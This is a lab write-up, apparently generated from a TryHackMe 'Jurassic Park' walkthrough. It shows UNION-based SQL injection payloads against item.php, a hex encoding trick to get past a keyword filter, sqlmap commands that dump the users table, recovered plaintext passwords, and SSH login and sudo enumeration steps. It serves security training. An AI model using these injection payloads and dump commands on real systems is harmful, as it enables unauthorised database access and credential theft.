# Jurassic Park

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5571D7F9BBC8CEF6`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/Jurassic Park.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/Jurassic%20Park.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Dennis Nedry "secured" the web app — but left exploitable SQLi on the shop. Your path: dump the database, log in over SSH, find hidden flags, then abuse sudo scp for root. Objectives: Identify the shop database and table structure via SQLi Recover Dennis's SSH password from park.users Locate flags 1–3 on the box (flag 4 does not exist) Escalate with sudo scp and read flag 5

## Concept

Dennis Nedry "secured" the web app — but left exploitable SQLi on the shop. Your path: dump the database, log in over SSH, find hidden flags, then abuse sudo scp for root. Objectives: Identify the shop database and table structure via SQLi Recover Dennis's SSH password from park.users Locate flags 1–3 on the box (flag 4 does not exist) Escalate with sudo scp and read flag 5

## Objective

Reproduce the documented solution for Jurassic Park and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- Reconnaissance (command 2)
- Manual UNION (quick answers)
- Manual UNION (quick answers) (command 2)

## Tools

nmap, sqlmap, file

## Phases

### recon: Reconnaissance

Add to /etc/hosts: Browse port 80 — a Jurassic Park souvenir shop. Notable findings: robots.txt → Wubbalubbadubdub HTML comment on the homepage: hidden video at assets/theme.mp3 (easter egg — turn volume up) Shop at /shop.php; items link to /item.php?id= Item id=5 reveals Dennis's WAF note: blocked characters include ', #, DROP, username, @, ----.

```bash
nmap -sV -sC -p- -T4
```

**Expected:** reveals Dennis's WAF note: blocked characters include ', #, DROP, username, @, ----.

### recon: Reconnaissance (command 2)

Add to /etc/hosts: Browse port 80 — a Jurassic Park souvenir shop. Notable findings: robots.txt → Wubbalubbadubdub HTML comment on the homepage: hidden video at assets/theme.mp3 (easter egg — turn volume up) Shop at /shop.php; items link to /item.php?id= Item id=5 reveals Dennis's WAF note: blocked characters include ', #, DROP, username, @, ----.

Documented artifact:
  jurassicpark.thm

**Expected:** reveals Dennis's WAF note: blocked characters include ', #, DROP, username, @, ----.

### analysis: Manual UNION (quick answers)

Find injectable columns: Columns 2, 4, and 5 are reflected. Examples: The shop DB is park. Table items has 5 columns: id, package, price, information, sold. Table users holds credentials. The word username is filtered — use hex 0x757365726e616d65 instead: Passwords: D0nt3ATM3, ih8dinos. User dennis maps to ih8dinos.

Documented artifact:
http://jurassicpark.thm/item.php?id=5 union select 1,2,3,4,5

### analysis: Manual UNION (quick answers) (command 2)

Find injectable columns: Columns 2, 4, and 5 are reflected. Examples: The shop DB is park. Table items has 5 columns: id, package, price, information, sold. Table users holds credentials. The word username is filtered — use hex 0x757365726e616d65 instead: Passwords: D0nt3ATM3, ih8dinos. User dennis maps to ih8dinos.

Documented artifact:
# database name
/item.php?id=5 union select 1,database(),3,version(),5

# all schemas
/item.php?id=5 union select 1,(select group_concat(schema_name,"\r\n") from information_schema.schemata),3,version(),5

# tables and columns
/item.php?id=5 union select 1,(select group_concat(table_name,":",column_name) from information_schema.columns where table_schema=database()),3,4,5

### analysis: Manual UNION (quick answers) (command 3)

Find injectable columns: Columns 2, 4, and 5 are reflected. Examples: The shop DB is park. Table items has 5 columns: id, package, price, information, sold. Table users holds credentials. The word username is filtered — use hex 0x757365726e616d65 instead: Passwords: D0nt3ATM3, ih8dinos. User dennis maps to ih8dinos.

```bash
/item.php?id=5 union select 1,(select group_concat(0x757365726e616d65,":",password) from park.users),3,4,5
```

### exfiltration: sqlmap (automated dump)

Capture a request from DevTools (click "Buy" on shop.php → copy request headers), then: Or directly:

```bash
sqlmap -r shop.request -dbms=mysql --dbs
sqlmap -r shop.request -dbms=mysql -D park -T items --dump
sqlmap -r shop.request -dbms=mysql -D park -T users --dump
```

### exfiltration: sqlmap (automated dump) (command 2)

Capture a request from DevTools (click "Buy" on shop.php → copy request headers), then: Or directly:

```bash
sqlmap -u 'http://jurassicpark.thm/item.php?id=5' --dump -D park
```

### analysis: Stage 2 — SSH as dennis

Banner confirms Ubuntu 16.04.5 LTS.

```bash
ssh dennis@jurassicpark.thm
# password: <REDACTED_SECRET>
```

### analysis: Stage 2 — SSH as dennis (command 2)

Banner confirms Ubuntu 16.04.5 LTS.

```bash
cat /etc/os-release   # or lsb_release -a
uname -a
```

### flag_recovery: Flag 1 — home directory

The file has two lines: a congrats message and the hash to submit on THM.

```bash
cat ~/flag1.txt
```

### flag_recovery: Flag 3 — bash history

.bash_history is not linked to /dev/null on this box:

```bash
head ~/.bash_history
# Flag3:
```

### privilege_escalation: Stage 5 — Privilege escalation → flag 5

Enumerate sudo rights: test.sh in Dennis's home hints at /root/flag5.txt.

```bash
sudo -l
```

**Expected:** User dennis may run the following commands:
    (ALL) NOPASSWD: /usr/bin/scp

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/Jurassic Park.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/Jurassic%20Park.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
